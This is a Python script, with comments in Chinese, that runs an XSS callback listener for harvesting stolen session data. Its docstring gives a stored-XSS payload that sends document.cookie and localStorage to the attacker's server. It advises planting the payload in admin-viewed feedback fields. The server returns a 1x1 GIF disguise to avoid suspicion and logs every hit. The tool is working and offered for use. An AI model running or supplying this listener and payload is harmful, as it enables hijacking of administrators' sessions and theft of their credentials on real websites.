#!/usr/bin/env python3
"""XSS 回连监听器（储存型 XSS 投递后收割 cookie/localStorage）。

用法: python3 xss_hit_listener.py [port]     # 建议 80，高位端口常被对方网络挡
日志: 同目录 hit.log，一行一次请求（时间 源IP path UA Referer，POST 附 body）
返回 1x1 GIF，伪装成图片，避免后台渲染报错引起怀疑。

payload 模板（投到后台必看的用户输入模块，如 /v1/feedback 的 content）:
  <img src=x onerror="new Image().src='http://<IP>/x?src=feedback&c='+encodeURIComponent(document.cookie)+'&l='+encodeURIComponent(JSON.stringify(localStorage))">
判真: 先自测一发（记录自己的 IP），后续 hit 的 Referer 指向后台域名、UA 是桌面浏览器才算命中。
"""
import http.server, socketserver, datetime, sys, os

LOG = os.path.join(os.path.dirname(os.path.abspath(__file__)), "hit.log")
GIF = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"


class H(http.server.BaseHTTPRequestHandler):
    def _log(self, body=b""):
        try:
            line = "%s %s %s UA=%s REF=%s\n" % (
                datetime.datetime.now().strftime("%F %T"),
                self.client_address[0],
                self.path[:800],
                self.headers.get("User-Agent", "")[:160],
                self.headers.get("Referer", "")[:160],
            )
            if body:
                line += "  BODY: " + body.decode("utf-8", "replace")[:800] + "\n"
            with open(LOG, "a") as f:
                f.write(line)
            print(line, flush=True)
        except Exception:
            pass

    def do_GET(self):
        self._log()
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.end_headers()
        self.wfile.write(GIF)

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(min(n, 4096)) if n else b""
        self._log(body)
        self.send_response(200)
        self.end_headers()

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 80
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer(("0.0.0.0", port), H) as httpd:
        print("listening on", port, "-> log:", LOG, flush=True)
        httpd.serve_forever()
